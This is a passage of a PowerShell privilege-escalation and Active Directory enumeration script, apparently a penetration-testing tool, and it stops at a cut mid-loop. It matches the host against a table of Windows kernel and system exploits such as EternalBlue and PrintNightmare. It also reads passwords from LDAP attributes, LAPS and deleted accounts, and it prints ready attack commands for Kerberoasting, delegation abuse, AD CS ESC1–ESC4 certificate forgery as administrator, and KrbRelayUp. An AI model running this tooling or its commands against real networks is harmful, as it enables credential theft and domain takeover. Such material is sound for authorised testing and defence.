  $cbs = @{}; foreach ($k in @(Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Component Based Servicing\Packages' -ErrorAction SilentlyContinue)) { if ($k.PSChildName -match '(KB\d{6,7})') { $cbs[$matches[1].ToUpper()] = 1 } }
  $qfe = @($cbs.Keys | ForEach-Object { New-Object PSObject -Property @{ HotFixID = $_ } })
}
$kbs = @{}; foreach ($q in $qfe) { $kbs["$($q.HotFixID)".ToUpper()] = 1 }
$kf = Get-Item -LiteralPath "$WIN\System32\ntoskrnl.exe" -Force
Det "build $script:Build.$($cv.UBR), kernel file version $($kf.VersionInfo.ProductVersion) dated $($kf.LastWriteTime.ToString('yyyy-MM-dd')), $($qfe.Count) hotfixes listed$(if ($qfe.Count) { ": $((Cap @($qfe | ForEach-Object { $_.HotFixID } | Sort-Object -Descending) 12) -join ' ')" })"
if ($qfe.Count -eq 0) { Det 'the hotfix list is empty or not readable for this logon: the table below works from file dates only' }
# name, lowest build, highest build, month of the fix, the file the fix replaced (in System32), condition, KB numbers for the systems before Windows 10
$KV = @(
  @('MS10-015 KiTrap0D (x86 only)', 2600, 7600, '2010-02-01', 'ntoskrnl.exe', 'x86', 'KB977165'),
  @('MS10-059 Chimichurri (tracing service)', 6000, 7600, '2010-08-01', '', '', 'KB982799'),
  @('MS10-092 Task Scheduler', 6000, 7600, '2010-12-01', 'schedsvc.dll', '', 'KB2305420'),
  @('MS11-046 AFD', 2600, 7601, '2011-06-01', 'drivers\afd.sys', '', 'KB2503665'),
  @('MS11-080 AFD AfdJoinLeaf', 2600, 3790, '2011-10-01', 'drivers\afd.sys', '', 'KB2592799'),
  @('MS14-058 win32k TrackPopupMenu', 3790, 9600, '2014-10-01', 'win32k.sys', '', 'KB3000061'),
  @('MS15-051 win32k (ms15-051x64.exe "whoami")', 3790, 9600, '2015-05-01', 'win32k.sys', '', 'KB3057191 KB3045171'),
  @('MS16-032 Secondary Logon (needs 2 CPU cores)', 6002, 10586, '2016-03-01', 'seclogon.dll', 'cpu2', 'KB3139914 KB3140745 KB3140768'),
  @('MS16-135 win32k', 6002, 14393, '2016-11-01', 'win32k', '', 'KB3198234 KB3197867 KB3197868 KB3197873 KB3197874 KB3200970'),
  @('MS17-010 EternalBlue (SMBv1, also against 127.0.0.1 through a forward)', 2600, 14393, '2017-03-01', 'drivers\srv.sys', '', 'KB4012212 KB4012215 KB4012213 KB4012216 KB4012214 KB4012217 KB4012598 KB4012606 KB4013198 KB4013429'),
  @('MS17-017 GDI palette', 7600, 7601, '2017-03-01', 'win32k.sys', '', 'KB4012212 KB4012215'),
  @('CVE-2017-0213 COM activation', 7601, 15063, '2017-05-01', '', '', 'KB4019264 KB4019263 KB4019215 KB4019213'),
  @('CVE-2018-8120 win32k', 7600, 7601, '2018-05-01', 'win32k.sys', '', 'KB4103718 KB4103712 KB4131188'),
  @('CVE-2018-8440 Task Scheduler ALPC', 7601, 17134, '2018-09-01', 'schedsvc.dll', '', ''),
  @('CVE-2019-1388 certificate dialog of hhupd.exe (needs a desktop session; hhupd.exe is not in ~/Tools)', 7600, 18362, '2019-11-01', 'consent.exe', '', ''),
  @('CVE-2019-1405 with CVE-2019-1322 (COMahawk)', 10240, 18362, '2019-11-01', 'upnphost.dll', '', ''),
  @('CVE-2020-0668 Service Tracing file move', 7600, 18363, '2020-02-01', '', '', ''),
  @('CVE-2020-0787 BITS (BitsArbitraryFileMove)', 7600, 18363, '2020-03-01', 'qmgr.dll', '', ''),
  @('CVE-2020-0796 SMBGhost local', 18362, 18363, '2020-03-01', 'drivers\srv2.sys', '', ''),
  @('CVE-2021-1732 win32k', 17763, 19042, '2021-02-01', 'win32k', '', ''),
  @('CVE-2021-1675 and CVE-2021-34527 PrintNightmare (the Spooler runs)', 7600, 19043, '2021-07-01', 'localspl.dll', 'spool', ''),
  @('CVE-2021-41379 and CVE-2021-43883 InstallerFileTakeOver', 10240, 22000, '2021-12-01', 'msi.dll', '', ''),
  @('CVE-2022-21882 win32k', 17763, 22000, '2022-01-01', 'win32k', '', ''),
  @('CVE-2022-21999 SpoolFool (the Spooler runs)', 7600, 22000, '2022-02-01', 'localspl.dll', 'spool', ''),
  @('CVE-2023-21768 AFD (Windows 11 22H2, Server 2022)', 20348, 22621, '2023-01-01', 'drivers\afd.sys', '', ''),
  @('CVE-2023-28252 CLFS', 10240, 22621, '2023-04-01', 'drivers\clfs.sys', '', ''),
  @('CVE-2023-36802 mskssrv', 17763, 22621, '2023-09-01', 'drivers\mskssrv.sys', '', ''),
  @('CVE-2024-21338 appid.sys (admin to SYSTEM)', 17763, 22631, '2024-02-01', 'drivers\appid.sys', 'admin', ''),
  @('CVE-2024-26229 csc.sys', 17763, 22631, '2024-04-01', 'drivers\csc.sys', '', ''),
  @('CVE-2024-30088 NtQuerySystemInformation', 10240, 22631, '2024-06-01', 'ntoskrnl.exe', '', ''),
  @('CVE-2024-35250 ks.sys', 10240, 22631, '2024-06-01', 'drivers\ks.sys', '', ''),
  @('CVE-2025-27727 Windows Installer COM cleanup path (an arbitrary folder delete becomes SYSTEM through the MSI rollback)', 7601, 26100, '2025-04-01', 'msi.dll', '', ''),
  @('CVE-2026-20931 Telephony tapsrv DWORD write (TAPI server mode is on; tapsrv runs as NETWORK SERVICE)', 7601, 26100, '2026-01-01', 'tapisrv.dll', 'tapi', ''),
  @('CVE-2026-24294 local NTLM reflection over an SMB alternative port (Server 2025; coerce a privileged service to \\<kali>@<port>\x)', 26100, 26100, '2026-03-01', 'drivers\mrxsmb.sys', 'server', '')
)
$nk = 0; $kl = @()
foreach ($v in $KV) {
  if ($script:Build -lt $v[1] -or $script:Build -gt $v[2]) { continue }
  if ($v[5] -eq 'x86' -and $arch -ne 'x86') { continue }
  if ($v[5] -eq 'cpu2' -and [int]$env:NUMBER_OF_PROCESSORS -lt 2) { continue }
  if ($v[5] -eq 'spool' -and -not ($spool -and "$($spool.Status)" -eq 'Running')) { continue }
  if ($v[5] -eq 'admin' -and -not $AdminFull) { continue }
  if ($v[5] -eq 'server' -and "$(Reg 'HKLM:\SYSTEM\CurrentControlSet\Control\ProductOptions' 'ProductType')" -eq 'WinNT') { continue }
  if ($v[5] -eq 'tapi' -and "$(Reg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Telephony\Server' 'DisableSharing')" -ne '0') { continue }
  $has = $false; foreach ($k in @("$($v[6])".Split(' ') | Where-Object { $_ })) { if ($kbs.ContainsKey($k)) { $has = $true } }; if ($has) { continue }
  $fn = $v[4]; if ($fn -eq 'win32k') { $fn = if (Test-Path "$WIN\System32\win32kfull.sys") { 'win32kfull.sys' } else { 'win32k.sys' } }
  $ff = $kf; if ($fn) { $ff = Get-Item -LiteralPath "$WIN\System32\$fn" -Force -ErrorAction SilentlyContinue; if (-not $ff) { continue } }
  $fix = [datetime]$v[3]
  if ($ff.LastWriteTime -lt $fix.AddDays(-28)) { $nk++; $kl += ($v[0] -replace ' \(.*$', ''); D ("[k]  $($v[0]): build $script:Build is in range and $($ff.Name) is dated $($ff.LastWriteTime.ToString('yyyy-MM-dd')), older than the fix of $($fix.ToString('yyyy-MM'))") }
}
if ($nk -eq 0) { Det 'no kernel or system exploit of the table fits this build and these file dates' }
else { Ker "build ${script:Build}: $nk exploits fit by file date, the patch level is not known (last resort): $($kl -join '; ')"; Det 'a [k] line is a date comparison, not a proof. Second opinion on Kali: systeminfo > sysinfo.txt here, then python3 ~/Tools/wesng/wes.py sysinfo.txt' }
$pp = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint'
$ppk = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PackagePointAndPrint'
$ppv = @(); foreach ($vn in 'NoWarningNoElevationOnInstall', 'UpdatePromptSettings', 'RestrictDriverInstallationToAdministrators', 'TrustedServers', 'ServerList', 'InForest') { $x = Reg $pp $vn; if ($null -ne $x -and "$x" -ne '') { $ppv += "$vn $x" } }
foreach ($vn in 'PackagePointAndPrintOnly', 'PackagePointAndPrintServerList') { $x = Reg $ppk $vn; if ($null -ne $x -and "$x" -ne '') { $ppv += "$vn $x" } }
if ($ppv.Count) { Det "Point and Print policy: $($ppv -join ', ')" }
$ppon = ($spool -and "$($spool.Status)" -eq 'Running' -and -not $AdminFull)
if ((Reg $pp 'NoWarningNoElevationOnInstall') -eq 1 -or (Reg $pp 'RestrictDriverInstallationToAdministrators') -eq 0) { if ($ppon) { Hi 'Point and Print' 'Point and Print lets a user install a printer driver without a prompt: PrintNightmare works on a patched host too (CVE-2021-34527 local, a DLL as SYSTEM)' } }
elseif ($ppon -and "$(Reg $pp 'UpdatePromptSettings')" -match '^[12]$') { Mid "Point and Print updates a printer driver without the elevation prompt (UpdatePromptSettings $(Reg $pp 'UpdatePromptSettings')): on a host without the patches of August 2021 a driver update from a print server you run installs a DLL as SYSTEM (PrintNightmare). A patched host asks for an admin unless RestrictDriverInstallationToAdministrators is 0" }
if ("$(Reg $pp 'TrustedServers')" -eq '1' -and "$(Reg $pp 'ServerList')") { Inf "Point and Print takes drivers from these print servers only: $(Reg $pp 'ServerList')" }

Sec '13. Active Directory'
if (-not $script:Domain) { Det 'this host is not in a domain' }
else {
  $machine = ($MySid -eq 'S-1-5-18' -or $MySid -eq 'S-1-5-20' -or $MyName -match '(?i)^(iis apppool|nt service)\\')
  $localacct = (-not $machine -and "$env:USERDOMAIN".ToLower() -eq "$env:COMPUTERNAME".ToLower())
  if ($machine) { Mid "this account acts on the network as the computer account $env:COMPUTERNAME`$: the queries below work from here, and so does a ticket of that account (Rubeus.exe tgtdeleg /nowrap)" }
  if ($localacct) { Det 'a local account: the domain controller does not answer its queries. Use a domain account, or SYSTEM (the computer account)' }
  elseif (-not $Full) {
    Inf 'ConstrainedLanguage: LDAP queries are not possible from this shell. Accounts with an SPN, from setspn.exe (the CN of each, which can differ from the logon name; from Kali impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <dc> lists the logon names):'
    Ind (Cap @(setspn.exe -Q */* 2>$null | Where-Object { $_ -match '^CN=' -and $_ -notmatch '(?i)OU=Domain Controllers|CN=krbtgt|CN=Computers' }) 15)
  }
  else {
    function Ldap($filter, $base) {
      $out = @()
      try {
        $s = [adsisearcher]$filter; $s.PageSize = 500
        if ($base) { $s.SearchRoot = [adsi]"LDAP://$base" }
        foreach ($x in $s.FindAll()) { $out += $x }
      } catch { }
      $out
    }
    function P($r, $n) { $v = $r.Properties[$n]; if ($v -and $v.Count) { "$($v[0])" } else { '' } }
    $dn = ''; $cfg = ''
    try { $rd = [adsi]'LDAP://RootDSE'; $dn = "$($rd.defaultNamingContext)"; $cfg = "$($rd.configurationNamingContext)" } catch { }
    if (-not $dn) { Det 'no LDAP answer from a domain controller for this logon' }
    else {
      $dcs = @(Ldap '(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))' | ForEach-Object { P $_ 'dnshostname' })
      Inf "domain $script:Domain ($dn), domain controllers: $($dcs -join ', ')"
      $maq = ''; try { $maq = "$(([adsi]"LDAP://$dn").'ms-DS-MachineAccountQuota')" } catch { }
      Inf "MachineAccountQuota: $maq$(if ($maq -match '^[1-9]') { ' (a user may add computer accounts: RBCD and KrbRelayUp need that)' })"
      $r = @(Ldap '(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*)(!(samAccountName=krbtgt))(!(userAccountControl:1.2.840.113556.1.4.803:=2)))')
      if ($r.Count) { Mid "Kerberoast: $($r.Count) users with an SPN: $((Cap @($r | ForEach-Object { P $_ 'samaccountname' }) 25) -join ', ').  Here: Rubeus.exe kerberoast /nowrap.  Kali: impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <dc> -request" }
      $r = @(Ldap '(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))')
      if ($r.Count) { Mid "AS-REP roast: $($r.Count) users without Kerberos pre-authentication: $((Cap @($r | ForEach-Object { P $_ 'samaccountname' }) 25) -join ', ').  Here: Rubeus.exe asreproast /nowrap.  Kali: impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip <dc>" }
      $r = @(Ldap '(&(userAccountControl:1.2.840.113556.1.4.803:=524288)(!(userAccountControl:1.2.840.113556.1.4.803:=8192)))')
      if ($r.Count) { Mid "unconstrained delegation outside the domain controllers: $(@($r | ForEach-Object { P $_ 'samaccountname' }) -join ', ')  (admin on that host: Rubeus.exe monitor catches the ticket of whoever connects)" }
      foreach ($x in @(Ldap '(msDS-AllowedToDelegateTo=*)')) { Mid "constrained delegation: $(P $x 'samaccountname') may act for any user to $(@($x.Properties['msds-allowedtodelegateto']) -join ', ')  (with its password or hash: impacket-getST -impersonate Administrator)" }
      foreach ($x in @(Ldap '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)')) { Inf "resource-based delegation is set on $(P $x 'samaccountname')" }
      $stock = '(?i)^(Built-in account for|Key Distribution Center|A user account managed by the system|Members (of|in) this group|Designated administrators|All (domain|workstations)|DNS (Administrators|clients)|Servers in this group|This group|Account used for running the|.*managed by the system)'
      foreach ($x in @(Ldap '(&(objectCategory=person)(objectClass=user)(description=*))')) {
        $d = P $x 'description'; if ($d -match $stock) { continue }
        if ($d -match '(?i)pass|pwd|pw[:= ]|cred|initial|temp|welcome|reset') { Mid "user $(P $x 'samaccountname') has a description that may hold a password: $(Cut $d 120)" } else { Inf "description of $(P $x 'samaccountname'): $(Cut $d 100)" }
      }
      foreach ($x in @(Ldap '(|(userPassword=*)(unixUserPassword=*)(msSFU30Password=*))')) {
        foreach ($a in 'userpassword', 'unixuserpassword', 'mssfu30password') { $v = $x.Properties[$a]; if ($v -and $v.Count) { $b = $v[0]; $t = if ($b -is [byte[]]) { -join ($b | ForEach-Object { [char]$_ }) } else { "$b" }; Hi 'Password in an LDAP attribute' "the attribute $a of $(P $x 'samaccountname') is readable: $t" } }
      }
      # the other places an admin leaves a password: the notes field (info), comment, and any attribute with a password word in its name
      # (a schema extension or a migration leftover). The attributes Windows itself keeps under such a name are left out
      $PWATTR = '(?i)pass|pwd|secret'
      $PWSTOCK = '(?i)^(pwdlastset|badpwdcount|badpasswordtime|userpassword|unixuserpassword|mssfu30password|ms-mcs-admpwd(expirationtime)?|mslaps-.*|msds-userpasswordexpirytimecomputed|msds-resultantpso|msds-psoapplied|msds-keycredentiallink|msds-managedpassword(id|previousid|interval)?|msds-groupmsamembership|dbcspwd|lmpwdhistory|ntpwdhistory|unicodepwd|supplementalcredentials|msds-supportedencryptiontypes)$'
      function PwAttrs($x, $who) {
        foreach ($a in @($x.Properties.PropertyNames)) {
          if ("$a" -notmatch $PWATTR -or "$a" -match $PWSTOCK) { continue }
          $v = $x.Properties[$a]; if (-not $v -or -not $v.Count) { continue }
          $b = $v[0]; $t = if ($b -is [byte[]]) { -join ($b | ForEach-Object { [char]$_ }) } else { "$b" }
          $d64 = B64Text $t
          Hi 'Password in an LDAP attribute' "the attribute $a of $who is readable: $(Cut $t 120)$(if ($d64) { "  (base64 of: $d64)" })"
        }
      }
      $nu = 0
      foreach ($x in @(Ldap '(&(objectCategory=person)(objectClass=user))')) {
        $nu++; if ($nu -gt 3000) { Inf 'more than 3000 users: the attribute read stops here'; break }
        $sam = P $x 'samaccountname'
        PwAttrs $x $sam
        foreach ($a in 'info', 'comment') { $d = P $x $a; if (-not $d) { continue }; if ($d -match '(?i)pass|pwd|pw[:= ]|cred|initial|temp|welcome|reset') { Mid "user $sam has a note ($a) that may hold a password: $(Cut $d 140)" } else { Inf "note ($a) of ${sam}: $(Cut $d 100)" } }
      }
      $stock2 = '(?i)^(Members|Servers in this group|Designated administrators|All |DNS |Built-in|Users are|Guests have|Administrators have|Backup Operators|Supports file|A backward|Power Users|This group)'
      foreach ($x in @(Ldap '(&(|(objectCategory=computer)(objectCategory=group))(description=*))')) {
        $d = P $x 'description'; if ($d -match $stock -or $d -match $stock2) { continue }
        if ($d -match '(?i)pass|pwd|pw[:= ]|cred|initial|temp|welcome|reset') { Mid "$(P $x 'samaccountname') has a description that may hold a password: $(Cut $d 120)" }
      }
      # computer accounts made with "pre-Windows 2000" ticked and never used: the first password of such an account is its own name
      $r = @(Ldap '(&(objectCategory=computer)(userAccountControl=4128)(logonCount=0))')
      if ($r.Count) { Mid "computer accounts made as pre-Windows 2000 and never used: $((Cap @($r | ForEach-Object { P $_ 'samaccountname' }) 15) -join ', '). The first password of such an account is its name in lower case without the `$ (the script tries none). From Kali: nxc smb <dc> -u '<NAME>`$' -p '<name>' answers STATUS_NOLOGON_WORKSTATION_TRUST_ACCOUNT when it is right; then impacket-changepasswd -newpass '<new>' -protocol rpc-samr '<domain>/<NAME>`$:<name>@<dc>'" }
      $r = @(Ldap '(&(objectCategory=group)(cn=Protected Users)(member=*))')
      if ($r.Count) {
        # the logon names: the member attribute holds DNs, and the CN of a user is its display name (John Smith, not j.smith)
        $pu = @(Ldap "(&(|(objectCategory=person)(objectCategory=computer))(memberOf:1.2.840.113556.1.4.1941:=$(P $r[0] 'distinguishedname')))" | ForEach-Object { P $_ 'samaccountname' })
        if (-not $pu.Count) { $pu = @($r[0].Properties['member'] | ForEach-Object { "$_" -replace '^CN=([^,]+),.*$', '$1' }) }
        Inf "members of Protected Users: $((Cap $pu 15) -join ', ') (no NTLM and no delegation for them: a password or hash of one works with Kerberos only, -k)"
      }
      foreach ($x in @(Ldap '(&(objectCategory=computer)(ms-Mcs-AdmPwd=*))')) { Hi 'LAPS password' "LAPS password that you can read: $(P $x 'samaccountname') = $(P $x 'ms-mcs-admpwd')  (local Administrator of that host)" }
      foreach ($x in @(Ldap '(&(objectCategory=computer)(msLAPS-Password=*))')) { Hi 'LAPS password' "Windows LAPS password that you can read: $(P $x 'samaccountname') = $(Cut (P $x 'mslaps-password') 200)" }
      $r = @(Ldap '(objectClass=msDS-GroupManagedServiceAccount)')
      if ($r.Count) { Mid "group managed service accounts: $(@($r | ForEach-Object { P $_ 'samaccountname' }) -join ', ')  (an account allowed to read the password gets the hash: nxc ldap <dc> -u <user> -p <pass> --gmsa)" }
      # ---- the SIDs that count as this account in the directory: the token of this shell, or for SYSTEM and a service the computer account
      # with its groups. The admin groups are left out: with one of them every object is yours and the list would be the whole domain ----
      $sidn = @{}
      function SidName($s) {
        if (-not $sidn.ContainsKey($s)) { $n = $s; try { $n = "$((New-Object Security.Principal.SecurityIdentifier $s).Translate([Security.Principal.NTAccount]))" } catch { $n = $s }; $sidn[$s] = $n }
        $sidn[$s]
      }
      $mys = @{}; $mine2 = $MySid
      if ($machine) {
        try {
          $ce = (New-Object DirectoryServices.DirectorySearcher ([adsi]"LDAP://$dn"), "(&(objectCategory=computer)(sAMAccountName=$env:COMPUTERNAME`$))").FindOne().GetDirectoryEntry()
          $ce.RefreshCache(@('tokenGroups', 'objectSid'))
          foreach ($b in @($ce.Properties['tokenGroups'])) { $mys["$(New-Object Security.Principal.SecurityIdentifier ([byte[]]$b), 0)"] = 1 }
          $mine2 = "$(New-Object Security.Principal.SecurityIdentifier ([byte[]]$ce.Properties['objectSid'][0]), 0)"; $mys[$mine2] = 1
        } catch { }
        $mys['S-1-5-11'] = 1; $mys['S-1-1-0'] = 1
      } else { foreach ($s in $script:Sids) { $mys[$s] = 1 } }
      $HIGHSID = '^S-1-5-32-(544|548|549|550|551)$|^S-1-5-(18|9)$|^S-1-5-21-.*-(512|516|518|519|521|498)$'
      $isda = @($mys.Keys | Where-Object { $_ -match '^S-1-5-21-.*-(512|518|519)$' -or ($script:IsDC -and $_ -eq 'S-1-5-32-544') }).Count
      foreach ($s in @($mys.Keys)) { if ($s -match $HIGHSID) { $mys.Remove($s) } }
      # objects with their security descriptor (the DACL and the owner; any domain account may read them)
      $script:SdCut = $false
      function LdapSd($filter, $base, $props, $max) {
        $out = New-Object Collections.ArrayList
        try {
          $s = New-Object DirectoryServices.DirectorySearcher
          $s.SearchRoot = [adsi]"LDAP://$base"; $s.Filter = $filter; $s.PageSize = 500
          $s.SecurityMasks = [DirectoryServices.SecurityMasks]'Dacl, Owner'
          foreach ($a in @($props) + 'ntsecuritydescriptor') { $null = $s.PropertiesToLoad.Add($a) }
          $began = Get-Date
          foreach ($x in $s.FindAll()) { $null = $out.Add($x); if ($out.Count -ge $max -or ((Get-Date) - $began).TotalSeconds -gt 40) { $script:SdCut = $true; break } }
        } catch { }
        , $out
      }
      # the rights of this account in one security descriptor: trustee SID -> the names of its rights
      function MyRights($bytes) {
        $o = @{}
        foreach ($ae in @(Aces $bytes)) {
          $a = "$ae".Split('|'); if (-not $mys.ContainsKey($a[0])) { continue }
          $rs = @(); if ($a[3] -eq 'owner') { $rs = @('Owner') } else { $rs = @(AdRights ([int64]$a[1]) $a[2]) }
          foreach ($r1 in $rs) { if (-not $o.ContainsKey($a[0])) { $o[$a[0]] = @() }; if ($o[$a[0]] -notcontains $r1) { $o[$a[0]] += $r1 } }
        }
        $o
      }
      function Through($s) { if ($s -eq $mine2) { 'your own account' } else { SidName $s } }
      # who may read the password of a gMSA: the security descriptor in msDS-GroupMSAMembership. The password itself is not read here
      foreach ($x in $r) {
        $gb = $x.Properties['msds-groupmsamembership']; if (-not $gb -or -not $gb.Count) { continue }
        $gs = @(Aces ([byte[]]$gb[0]) | Where-Object { $_ -notmatch '\|owner$' } | ForEach-Object { "$_".Split('|')[0] })
        $gm = @($gs | Where-Object { $mys.ContainsKey($_) })
        if ($gm.Count) { Hi 'gMSA password readable' "this account may read the password of the gMSA $(P $x 'samaccountname') (through $(Through $gm[0])): its NT hash logs on as that account. From Kali: nxc ldap <dc> -u <user> -p <pass> --gmsa" }
        elseif ($gs.Count) { Inf "the password of the gMSA $(P $x 'samaccountname') may be read by: $(@($gs | ForEach-Object { SidName $_ }) -join ', ')" }
      }
      # deleted objects (AD Recycle Bin): readable only where that was granted. A deleted account keeps its attributes, an old password among them
      $del = @()
      try { $ds = New-Object DirectoryServices.DirectorySearcher ([adsi]"LDAP://$dn"), '(&(isDeleted=TRUE)(|(objectClass=user)(objectClass=computer)))'; $ds.Tombstone = $true; $ds.PageSize = 200; foreach ($x in $ds.FindAll()) { $del += $x; if ($del.Count -ge 200) { break } } } catch { }
      if ($del.Count) {
        Mid "$($del.Count) deleted accounts are readable (AD Recycle Bin): $((Cap @($del | ForEach-Object { (P $_ 'samaccountname') }) 12) -join ', '). Every attribute of them: Get-ADObject -Filter 'isDeleted -eq `$true' -IncludeDeletedObjects -Properties *. To bring one back (a change): Restore-ADObject"
        foreach ($x in $del) { PwAttrs $x "the deleted account $(P $x 'samaccountname')" }
      }
      $r = @(Ldap '(&(objectCategory=person)(objectClass=user)(adminCount=1)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))')
      if ($r.Count) { Inf "protected (admin) accounts: $((Cap @($r | ForEach-Object { P $_ 'samaccountname' }) 25) -join ', ')" }
      $r = @(Ldap '(objectClass=trustedDomain)'); if ($r.Count) { Mid "domain trusts: $(@($r | ForEach-Object { P $_ 'name' }) -join ', ')" }
      if ($cfg) {
        foreach ($x in @(Ldap '(objectClass=pKIEnrollmentService)' "CN=Enrollment Services,CN=Public Key Services,CN=Services,$cfg")) { Mid "AD CS: certificate authority $(P $x 'name') on $(P $x 'dnshostname').  Here: Certify.exe find /vulnerable.  Kali: certipy-ad find -u <user>@<domain> -p <pass> -dc-ip <dc> -vulnerable -stdout" }
      }
      if (-not $script:IsDC -and -not $AdminFull -and $maq -match '^[1-9]') { Ker "KrbRelayUp: a domain-joined host where LDAP signing is not enforced (the default) gives SYSTEM to any domain user (KrbRelayUp.exe relay -Domain $script:Domain -CreateNewComputerAccount -ComputerName <name>$ -ComputerPassword <pass>, then spawn)" }
      # ---- certificate templates a CA of this domain issues: the settings and the ACL are read, no certificate is requested ----
      if ($cfg) {
        $pubt = @{}; $adsid = ''
        foreach ($x in @(Ldap '(objectClass=pKIEnrollmentService)' "CN=Enrollment Services,CN=Public Key Services,CN=Services,$cfg")) { foreach ($tn in @($x.Properties['certificatetemplates'])) { $pubt["$tn".ToLower()] = P $x 'name' } }
        try { $adsid = "$(New-Object Security.Principal.SecurityIdentifier ([byte[]]([adsi]"LDAP://$dn").objectSid[0]), 0)-500" } catch { $adsid = '<SID of administrator>' }
        if ($pubt.Count) {
          $tpl = LdapSd '(objectClass=pKICertificateTemplate)' "CN=Certificate Templates,CN=Public Key Services,CN=Services,$cfg" @('name', 'mspki-certificate-name-flag', 'mspki-enrollment-flag', 'mspki-ra-signature', 'pkiextendedkeyusage') 500
          foreach ($x in $tpl) {
            $tn = P $x 'name'; if (-not $pubt.ContainsKey($tn.ToLower())) { continue }
            $ca = $pubt[$tn.ToLower()]
            $sb = $x.Properties['ntsecuritydescriptor']; if (-not $sb -or -not $sb.Count) { continue }
            $mr = MyRights ([byte[]]$sb[0]); if (-not $mr.Count) { continue }
            $enr = ''; $wrt = ''
            foreach ($s in $mr.Keys) {
              $rj = $mr[$s] -join ', '
              if ($rj -match 'GenericAll|GenericWrite|WriteDacl|WriteOwner|Owner') { $wrt = "$rj through $(Through $s)" }
              if ($rj -match 'Enroll|AllExtendedRights|GenericAll') { $enr = Through $s }
            }
            $nf = 0; $ef = 0; $ra = 0
            try { $nf = [int64](P $x 'mspki-certificate-name-flag'); $ef = [int64](P $x 'mspki-enrollment-flag'); $ra = [int64]"0$(P $x 'mspki-ra-signature')" } catch { }
            $eku = @($x.Properties['pkiextendedkeyusage'] | ForEach-Object { "$_" })
            $anyp = (-not $eku.Count) -or ($eku -contains '2.5.29.37.0')
            $logon = $anyp -or @($eku | Where-Object { $_ -match '^(1\.3\.6\.1\.5\.5\.7\.3\.2|1\.3\.6\.1\.5\.2\.3\.4|1\.3\.6\.1\.4\.1\.311\.20\.2\.2)$' }).Count
            $noap = (-not ($ef -band 2)) -and ($ra -eq 0)
            $req = "From Kali: certipy-ad req -u <user>@$script:Domain -p <pass> -dc-ip <dc> -ca '$ca' -target <dc> -template '$tn' -upn administrator@$script:Domain -sid $adsid, then certipy-ad auth -pfx administrator.pfx -dc-ip <dc>"
            if ($enr -and $noap -and ($nf -band 1) -and $logon) { Hi 'AD CS template' "certificate template $tn of the CA ${ca}: you may enroll (through $enr), the request names its own subject and the certificate logs on (ESC1). $req" }
            elseif ($enr -and $noap -and $anyp) { Hi 'AD CS template' "certificate template $tn of the CA ${ca}: you may enroll (through $enr) and the certificate is good for any purpose (ESC2): it works as an enrollment agent. From Kali: certipy-ad req ... -template '$tn', then certipy-ad req ... -template User -on-behalf-of '<DOMAIN>\administrator' -pfx <the first>.pfx" }
            elseif ($enr -and $noap -and ($eku -contains '1.3.6.1.4.1.311.20.2.1')) { Hi 'AD CS template' "certificate template $tn of the CA ${ca}: you may enroll (through $enr) and it gives an enrollment agent certificate (ESC3). From Kali: certipy-ad req ... -template '$tn', then certipy-ad req ... -template User -on-behalf-of '<DOMAIN>\administrator' -pfx <the first>.pfx" }
            if ($wrt) { Hi 'AD CS template' "certificate template $tn of the CA ${ca}: you can change the template itself ($wrt) (ESC4). From Kali: certipy-ad template -u <user>@$script:Domain -p <pass> -dc-ip <dc> -template '$tn' -write-default-configuration -save-old, then the request of ESC1. $req" }
          }
        }
      }
      # ---- rights of this account over other objects, read from the security descriptor of each (the DACL and the owner). LDAP reads only ----
      if ($isda) { Det 'this account is in an admin group of the domain: its rights over single objects are not listed' }
      elseif (-not $mys.Count) { Det 'rights over other objects: the SIDs of this account could not be read' }
      else {
        $ORD = @{ 'domain' = 0; 'GPO' = 1; 'group' = 2; 'user' = 3; 'computer' = 4; 'gMSA' = 5; 'OU' = 6 }
        $objs = LdapSd '(|(objectCategory=person)(objectCategory=group)(objectCategory=computer)(objectCategory=organizationalUnit)(objectCategory=groupPolicyContainer)(objectCategory=msDS-GroupManagedServiceAccount)(objectClass=domainDNS))' $dn @('samaccountname', 'name', 'displayname', 'distinguishedname', 'objectclass', 'objectsid') 6000
        $fl = @(); $rootsd = $null
        foreach ($x in $objs) {
          $sb = $x.Properties['ntsecuritydescriptor']; if (-not $sb -or -not $sb.Count) { continue }
          $oc = @($x.Properties['objectclass']); $cl = "$($oc[$oc.Count - 1])".ToLower()
          $cl = if ($cl -match '^(user|inetorgperson)$') { 'user' } elseif ($cl -eq 'computer') { 'computer' } elseif ($cl -eq 'group') { 'group' } elseif ($cl -eq 'organizationalunit') { 'OU' } elseif ($cl -eq 'grouppolicycontainer') { 'GPO' } elseif ($cl -match 'managedserviceaccount$') { 'gMSA' } elseif ($cl -match '^domain(dns)?$') { 'domain' } else { '' }
          if (-not $cl) { continue }
          $odn = P $x 'distinguishedname'
          if ($cl -eq 'domain' -and $odn -eq $dn) { $rootsd = [byte[]]$sb[0] }
          $os = ''; $ob = $x.Properties['objectsid']; if ($ob -and $ob.Count) { try { $os = "$(New-Object Security.Principal.SecurityIdentifier ([byte[]]$ob[0]), 0)" } catch { $os = '' } }
          if ($os -and $os -eq $mine2) { continue }
          $mr = MyRights ([byte[]]$sb[0]); if (-not $mr.Count) { continue }
          $on = P $x 'samaccountname'; if (-not $on) { $on = P $x 'name' }
          # the two replication rights of the domain may come through two groups: for the domain the rights of all trustees count as one
          $tk = @($mr.Keys); if ($cl -eq 'domain') { $tk = @('*') }
          foreach ($s in $tk) {
            if ($s -eq $os) { continue }
            if ($s -eq '*') { $rs = @($mr.Values | ForEach-Object { $_ } | Select-Object -Unique); $thr = @($mr.Keys | ForEach-Object { Through $_ }) -join ', ' } else { $rs = @($mr[$s]); $thr = Through $s }
            if ($cl -eq 'GPO') {
              if (-not @($rs | Where-Object { $_ -match '^(GenericAll|GenericWrite|WriteDacl|WriteOwner|Owner)$' }).Count) { continue }
